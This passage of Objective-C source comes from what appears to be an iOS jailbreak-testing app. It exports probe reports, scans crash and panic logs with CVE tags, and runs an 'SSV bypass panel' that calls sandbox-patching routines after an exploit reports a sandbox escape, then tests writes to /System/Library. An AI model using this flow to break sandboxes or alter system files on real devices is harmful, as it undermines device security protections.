    // Library/Application Support (the share sheet reads these same paths).
    hub_suite_report_t reportCopy = *report;
    if (self.appSupportDir) {
        NSString *jsonPath = [self.appSupportDir stringByAppendingPathComponent:@"hub_suite_report.json"];
        NSString *txtPath = [self.appSupportDir stringByAppendingPathComponent:@"hub_suite_report.txt"];
        errno = 0;
        int src = hub_suite_export_files(&reportCopy,
                                         [jsonPath fileSystemRepresentation],
                                         [txtPath fileSystemRepresentation]);
        int se = errno;
        if (src == 0) {
            HubLogStep("PROBE", "L4 suite report exported -> %s and %s",
                       [jsonPath UTF8String], [txtPath UTF8String]);
        } else {
            HubLogErrno("PROBE", se, "L4 suite report export failed");
        }
    }
    free(report);

    dispatch_async(dispatch_get_main_queue(), ^{
        _lastSuiteReport = reportCopy;
        _hasSuiteReport = YES;
        self.suiteRunning = NO;
        self.probeRows = rows;
        self.probeSummaryText = summary;
        self.lastProbeISO = probeISO;
        [self refreshEscalationSummary];
        [self postChange];
    });
}

- (NSArray *)exportSuiteReportFiles {
    if (!_hasSuiteReport || !self.appSupportDir) return nil;
    NSString *jsonPath = [self.appSupportDir stringByAppendingPathComponent:@"hub_suite_report.json"];
    NSString *txtPath = [self.appSupportDir stringByAppendingPathComponent:@"hub_suite_report.txt"];
    hub_suite_report_t copy = _lastSuiteReport;
    errno = 0;
    int rc = hub_suite_export_files(&copy,
                                    [jsonPath fileSystemRepresentation],
                                    [txtPath fileSystemRepresentation]);
    int e = errno;
    if (rc != 0) {
        HubLogErrno("PROBE", e, "L4 suite report export failed (share)");
        return nil;
    }
    HubLogStep("PROBE", "L4 suite report exported for share -> %s and %s",
               [jsonPath UTF8String], [txtPath UTF8String]);
    return @[[NSURL fileURLWithPath:jsonPath], [NSURL fileURLWithPath:txtPath]];
}

// ---------------------------------------------------------------------------
// SSV panel (L5.3)
// ---------------------------------------------------------------------------

- (void)runSsvPanel {
    HubLogStep("UI", "Run SSV panel requested");
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        [self runSsvPanelInternal];
        dispatch_async(dispatch_get_main_queue(), ^{
            [self exportLogsInternal:NO];
            [self exportReportInternalWithReason:@"ssv-panel"];
        });
    });
}

- (void)runSsvPanelInternal {
    HubLogStep("SSV", "panel start");
    const char *probePath = "/System/Library/.w0lf_probe";
    int beforeErr = 0;
    char beforeDetail[192];
    int beforeRc = HubSSVWriteProbe(probePath, &beforeErr, beforeDetail, sizeof beforeDetail);
    NSString *beforeStatus = (beforeRc == 0) ? @"PASS (write+delete succeeded)"
                            : (beforeRc == 1) ? @"DENIED/BLOCKED" : @"FAIL";
    HubLogErrno("SSV", beforeErr, "before write test path=%s result=%s detail=%s",
                probePath, [beforeStatus UTF8String], beforeDetail);

    NSString *patchResult = nil;
    NSString *checkResult = nil;
    NSString *afterStatus = @"not run";
    int afterErr = 0;
    char afterDetail[192];
    afterDetail[0] = '\0';
    BOOL active = NO;
    NSString *verdict = nil;

    if (hub_guard_is_disabled()) {
        patchResult = @"skipped (panic guard disabled)";
        checkResult = @"skipped (panic guard)";
        afterStatus = @"not run (panic guard)";
        verdict = @"unavailable (panic guard disabled)";
        HubLogStep("SSV", "gated: panic guard disabled");
    } else if (hub_guard_is_safe_mode()) {
        patchResult = @"skipped (safe mode)";
        checkResult = @"skipped (safe mode)";
        afterStatus = @"not run (safe mode)";
        verdict = @"unavailable (safe mode)";
        HubLogStep("SSV", "gated: safe mode enabled");
    } else if (!exploit_is_done()) {
        patchResult = @"unavailable (exploit not done - sandbox not escaped)";
        checkResult = @"not run";
        afterStatus = @"not run (exploit not done)";
        verdict = @"unavailable (non-escaped device)";
        HubLogStep("SSV", "gated: exploit_is_done=NO (non-escaped device)");
    } else {
        HubLogStep("SSV", "calling patch_sandbox_ext()");
        errno = 0;
        int pr = patch_sandbox_ext();
        int pe = errno;
        NSString *patchErr = pr == 0 ? @"" : [NSString stringWithFormat:@" errno=%d (%s)", pe, strerror(pe)];
        patchResult = [NSString stringWithFormat:@"patch_sandbox_ext()=%d%@%@", pr,
                       pr == 0 ? @" (success)" : @" (failed)", patchErr];
        HubLogStep("SSV", "patch_sandbox_ext returned %d (errno=%d %s)", pr, pe, strerror(pe));

        HubLogStep("SSV", "calling check_sandbox_var_rw()");
        int cr = check_sandbox_var_rw();
        checkResult = [NSString stringWithFormat:@"check_sandbox_var_rw()=%d%s", cr,
                       cr == 0 ? " (rw confirmed)" : " (not rw)"];
        HubLogStep("SSV", "check_sandbox_var_rw returned %d", cr);

        int afterRc = HubSSVWriteProbe(probePath, &afterErr, afterDetail, sizeof afterDetail);
        afterStatus = (afterRc == 0) ? @"PASS (write+delete succeeded)"
                    : (afterRc == 1) ? @"DENIED/BLOCKED" : @"FAIL";
        HubLogErrno("SSV", afterErr, "after write test path=%s result=%s detail=%s",
                    probePath, [afterStatus UTF8String], afterDetail);
        active = (pr == 0 && cr == 0) ? YES : NO;
        verdict = active
            ? [NSString stringWithFormat:@"patch+check active; SSV write test: %@", afterStatus]
            : [NSString stringWithFormat:@"patch/check not confirmed (patch=%d check=%d); SSV write test: %@", pr, cr, afterStatus];
    }

    NSString *beforeErrStr = beforeErr ? [NSString stringWithFormat:@" errno=%d (%s)", beforeErr, strerror(beforeErr)] : @"";
    NSString *afterErrStr = afterErr ? [NSString stringWithFormat:@" errno=%d (%s)", afterErr, strerror(afterErr)] : @"";
    NSString *text =
        [NSString stringWithFormat:
            @"SSV bypass panel (L5.3)\n"
             "probe path: %s\n"
             "before (raw POSIX create/write/delete): %@%@\n"
             "patch_sandbox_ext: %@\n"
             "check_sandbox_var_rw: %@\n"
             "after (raw POSIX create/write/delete): %@%@\n"
             "verdict: %@",
         probePath,
         beforeStatus, beforeErrStr,
         patchResult,
         checkResult,
         afterStatus, afterErrStr,
         verdict];

    NSDictionary *state = @{
        @"probe_path": HubStr(probePath),
        @"before_status": beforeStatus,
        @"before_errno": @(beforeErr),
        @"before_detail": HubStr(beforeDetail),
        @"patch_result": patchResult,
        @"check_result": checkResult,
        @"after_status": afterStatus,
        @"after_errno": @(afterErr),
        @"after_detail": HubStr(afterDetail),
        @"active": @(active),
        @"verdict": verdict,
    };

    dispatch_async(dispatch_get_main_queue(), ^{
        self.ssvActive = active;
        self.ssvState = state;
        self.ssvText = text;
        [self refreshEscalationSummary];
        [self postChange];
    });
    HubLogStep("SSV", "panel end: %s", [verdict UTF8String]);
}

// ---------------------------------------------------------------------------
// panic viewer (L6.4)
// ---------------------------------------------------------------------------

- (NSArray *)crashDirectories {
    NSString *home = NSHomeDirectory();
    NSArray *candidates = @[
        [home stringByAppendingPathComponent:@"Library/Logs/CrashReporter"],
        [home stringByAppendingPathComponent:@"Library/Logs/DiagnosticReports"],
        [home stringByAppendingPathComponent:@"Library/Logs/CrashReporter/DiagnosticReports"],
        self.crashDir ?: [self.documentsDir stringByAppendingPathComponent:@"crash"],
        @"/var/mobile/Library/Logs/CrashReporter",
        @"/var/mobile/Library/Logs/CrashReporter/DiagnosticReports",
        @"/var/mobile/Library/Logs/DiagnosticReports",
        @"/private/var/mobile/Library/Logs/CrashReporter",
        @"/private/var/mobile/Library/Logs/DiagnosticReports",
        @"/Library/Logs/CrashReporter",
    ];
    return candidates;
}

- (void)scanPanics {
    HubLogStep("UI", "Scan crash/panic dirs requested");
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        [self scanPanicsInternalWithReason:@"manual"];
    });
}

- (void)scanPanicsInternalWithReason:(NSString *)reason {
    HubLogStep("PANIC", "scan start (reason=%s)", [reason UTF8String] ?: "?");
    hub_panic_list_t *list = (hub_panic_list_t *)calloc(1, sizeof(*list));
    if (!list) {
        HubLogStep("PANIC", "alloc failed");
        return;
    }
    NSMutableString *note = [NSMutableString string];
    NSMutableSet *seen = [NSMutableSet set];
    NSFileManager *fm = [NSFileManager defaultManager];
    for (NSString *dir in [self crashDirectories]) {
        if (!dir.length || [seen containsObject:dir]) continue;
        [seen addObject:dir];
        BOOL isDir = NO;
        BOOL exists = [fm fileExistsAtPath:dir isDirectory:&isDir];
        if (!exists) {
            HubLogErrno("PANIC", ENOENT, "scan dir missing: %s", [dir UTF8String]);
            [note appendFormat:@"%@: missing (errno=%d)\n", dir, ENOENT];
            continue;
        }
        if (!isDir) {
            HubLogStep("PANIC", "scan path is not a dir: %s", [dir UTF8String]);
            [note appendFormat:@"%@: not a directory\n", dir];
            continue;
        }
        errno = 0;
        int added = hub_panic_scan_dir([dir fileSystemRepresentation], list);
        int e = errno;
        if (added < 0) {
            HubLogErrno("PANIC", e, "scan dir failed: %s", [dir UTF8String]);
            [note appendFormat:@"%@: opendir failed errno=%d (%s)\n", dir, e, strerror(e)];
        } else {
            HubLogStep("PANIC", "scan dir ok: %s added=%d total=%zu parse_errors=%zu",
                       [dir UTF8String], added, list->count, list->parse_errors);
            [note appendFormat:@"%@: added=%d errno=%d\n", dir, added, e];
        }
    }

    NSMutableArray *rows = [NSMutableArray arrayWithCapacity:list->count];
    NSMutableString *summary = [NSMutableString stringWithFormat:
        @"crash/panic scan (%s): %zu entries, %zu parse errors\n",
        [reason UTF8String] ?: "?", list->count, list->parse_errors];
    for (size_t i = 0; i < list->count; i++) {
        hub_panic_entry_t *e = &list->entries[i];
        [rows addObject:@{
            @"file": HubStr(e->file_path),
            @"file_name": HubStr(e->file_name),
            @"parsed_ok": @(e->parsed_ok ? YES : NO),
            @"parse_error": HubStr(e->parse_error),
            @"kind": HubStr(e->kind),
            @"cve": HubStr(e->cve),
            @"bb": HubStr(e->bb),
            @"note": HubStr(e->note),
            @"signature": HubStr(e->signature),
            @"ios": HubStr(e->ios),
            @"xnu": HubStr(e->xnu),
            @"exception": HubStr(e->exception),
            @"termination": HubStr(e->termination),
            @"capture": HubStr(e->capture),
            @"bug_type": HubStr(e->bug_type),
            @"size": @(e->file_size),
        }];
        [summary appendFormat:@"[%@] %@ — %@ / %@ — %@\n    sig: %@\n",
            HubStr(e->kind), HubStr(e->file_name), HubStr(e->cve), HubStr(e->bb), HubStr(e->note), HubStr(e->signature)];
        if (e->parse_error[0]) {
            [summary appendFormat:@"    parse_error: %@\n", HubStr(e->parse_error)];
        }
        if (e->ios[0] || e->xnu[0]) {
            [summary appendFormat:@"    ios: %@  xnu: %@\n", HubStr(e->ios), HubStr(e->xnu)];
        }
        HubLogStep("PANIC", "entry %zu file=%s kind=%s cve=%s bb=%s parsed=%d error=%s sig=%s",
                   i, e->file_name, e->kind, e->cve, e->bb, e->parsed_ok, e->parse_error, e->signature);
    }

    NSString *scanned = [NSString stringWithString:note];
    NSString *summaryCopy = [NSString stringWithString:summary];
    dispatch_async(dispatch_get_main_queue(), ^{
        if (_panicList) free(_panicList);
        _panicList = list;
        self.scannedCrashDirsText = scanned;
        self.panicRows = rows;
        self.panicSummaryText = summaryCopy;
        [self postChange];
    });
    HubLogStep("PANIC", "scan end: entries=%zu parse_errors=%zu", list->count, list->parse_errors);
}

- (void)refreshPanicSummary {
    [self postChange];
}

- (void)exportCrashReport {
    HubLogStep("UI", "Export crash report requested");
    if (!_panicList) {
        HubLogStep("PANIC", "no scan yet; scanning before export");
        // Run a synchronous scan on a temporary list if called before auto-scan.
        hub_panic_list_t *list = (hub_panic_list_t *)calloc(1, sizeof(*list));
        if (!list) return;
        NSMutableString *note = [NSMutableString string];
        for (NSString *dir in [self crashDirectories]) {
            BOOL isDir = NO;
            if (![[NSFileManager defaultManager] fileExistsAtPath:dir isDirectory:&isDir] || !isDir) continue;
            int added = hub_panic_scan_dir([dir fileSystemRepresentation], list);
            [note appendFormat:@"%@: added=%d\n", dir, added];
        }
        _panicList = list;
        self.scannedCrashDirsText = [note copy];
    }
    NSString *utc = HubISO8601Now();
    NSString *note = self.scannedCrashDirsText ?: @"";
    errno = 0;
    int rc = hub_panic_export_bundle(_panicList, [self.crashReportPath UTF8String],
                                     [utc UTF8String], [note UTF8String]);
    int e = errno;
    if (rc == 0) {
        HubLogStep("PANIC", "exported crash bundle -> %s (entries=%zu parse_errors=%zu)",
                   [self.crashReportPath UTF8String], _panicList->count, _panicList->parse_errors);
    } else {
        HubLogErrno("PANIC", e, "crash bundle export failed -> %s", [self.crashReportPath UTF8String]);
    }
    [self exportLogsInternal:NO];
}

// ---------------------------------------------------------------------------
// log export (L6.3)
// ---------------------------------------------------------------------------

- (BOOL)exportLogs {
    HubLogStep("UI", "Export logs requested");
    return [self exportLogsInternal:YES];
}

- (void)exportLogsQuiet {
    [self exportLogsInternal:NO];
}

- (BOOL)exportLogsInternal:(BOOL)explicitExport {
    if (self.exportingLogs) return NO;
    if (!self.documentsLogPath || !self.appSupportLogPath) return NO;
    self.exportingLogs = YES;
    unsigned long totalBefore = hub_log_view_total();
    errno = 0;
    int rc1 = hub_log_view_export([self.documentsLogPath fileSystemRepresentation]);
    int e1 = errno;
    errno = 0;
    int rc2 = hub_log_view_export([self.appSupportLogPath fileSystemRepresentation]);
    int e2 = errno;
    self.lastExportedTotal = totalBefore;
    self.exportingLogs = NO;
    if (rc1 != 0 || rc2 != 0) {
        HubLogErrno("LOG", rc1 != 0 ? e1 : e2,
                    "verbose log export failed docs_rc=%d appSupport_rc=%d docs=%s appSupport=%s",
                    rc1, rc2,
                    [self.documentsLogPath UTF8String] ?: "(nil)",
                    [self.appSupportLogPath UTF8String] ?: "(nil)");
        return NO;
    }
    if (explicitExport) {
        HubLogStep("LOG", "exported verbose log (%d stored / %lu total) -> %s and %s",
                   hub_log_view_count(), totalBefore,
                   [self.documentsLogPath UTF8String], [self.appSupportLogPath UTF8String]);
    }
    return YES;
}

// ---------------------------------------------------------------------------
// report export (L5.5)
// ---------------------------------------------------------------------------

- (void)exportReport {
    HubLogStep("UI", "Export report requested");
    [self refreshKernelInfo];
    [self refreshEscalationSummary];
    [self exportReportInternalWithReason:@"manual"];
    [self exportLogsInternal:NO];
}

- (void)exportReportInternalWithReason:(NSString *)reason {
    if (!self.reportPath) return;
    if (!self.deviceInfo) [self refreshDeviceInfo];
    if (!self.runnerState) [self refreshRunnerDynamic];
    NSString *utc = HubISO8601Now();

    NSDictionary *logPaths = @{
        @"documents": self.documentsLogPath ?: @"",
        @"app_support": self.appSupportLogPath ?: @"",
        @"report": self.reportPath ?: @"",
        @"crash_report": self.crashReportPath ?: @"",
        @"suite_json": self.appSupportDir ? [self.appSupportDir stringByAppendingPathComponent:@"hub_suite_report.json"] : @"",
        @"suite_txt": self.appSupportDir ? [self.appSupportDir stringByAppendingPathComponent:@"hub_suite_report.txt"] : @"",
        @"verbose_log_path": self.documentsLogPath ?: @"",
    };
    NSDictionary *timestamps = @{
        @"launch_utc": self.launchISO ?: @"",
        @"report_utc": utc,
        @"last_probe_utc": self.lastProbeISO ?: @"",
    };
    NSDictionary *crashScan = @{
        @"summary": self.panicSummaryText ?: @"",
        @"scanned_dirs": self.scannedCrashDirsText ?: @"",
        @"rows": self.panicRows ?: @[],
    };
    NSDictionary *report = @{
        @"schema_version": @2,
        @"generated_utc": utc,
        @"reason": reason ?: @"manual",
        @"app": @{
            @"bundle_id": [[NSBundle mainBundle] bundleIdentifier] ?: @"",
            @"version": [[[NSBundle mainBundle] infoDictionary] objectForKey:@"CFBundleShortVersionString"] ?: @"",
            @"build": [[[NSBundle mainBundle] infoDictionary] objectForKey:@"CFBundleVersion"] ?: @"",
            @"build_type": self.buildType ?: @"",
        },
        @"device": self.deviceInfo ?: @{},
        @"offsets": self.offsetsInfo ?: @{},
        @"kernel_info": self.kernelInfo ?: @{},
        @"guard": @{
            @"disabled": @(self.guardDisabled),
            @"safe_mode": @(hub_guard_is_safe_mode() ? YES : NO),
            @"crash_count": @(hub_guard_crash_count()),
            @"kernel_allowed": @(hub_guard_kernel_allowed() ? YES : NO),
        },
        @"app_group": @{
            @"identifier": HubStr(WORSE_QUERY_DEFAULT_GROUP),
            @"available": @(worse_query_group_available(WORSE_QUERY_DEFAULT_GROUP) ? YES : NO),
        },
        @"compatibility": self.compatibility ?: @{},
        @"runner": self.runnerState ?: @{},
        @"escalation": self.escalation ?: @{},
        @"ssv_panel": self.ssvState ?: @{},
        @"probes": @{
            @"summary": self.probeSummaryText ?: @"",
            @"results": self.probeRows ?: @[],
        },
        @"crash_scan": crashScan,
        @"log_paths": logPaths,
        @"verbose_log_path": self.documentsLogPath ?: @"",
        @"timestamps": timestamps,
    };

    NSError *err = nil;
    NSData *data = [NSJSONSerialization dataWithJSONObject:report
                                                   options:NSJSONWritingPrettyPrinted
                                                     error:&err];
    if (!data) {
        HubLogStep("REPORT", "JSON serialization failed: %s",
                   [[err localizedDescription] UTF8String] ?: "(unknown)");
        return;
    }
    errno = 0;
    int rc = HubWriteFile([self.reportPath fileSystemRepresentation], data.bytes, data.length);
    int e = errno;
    if (rc == 0) {
        HubLogStep("REPORT", "exported %lu bytes -> %s (reason=%s)",
                   (unsigned long)data.length, [self.reportPath UTF8String],
                   [reason UTF8String] ?: "?");
    } else {
        HubLogErrno("REPORT", e, "write failed -> %s", [self.reportPath UTF8String]);
    }
}

@end
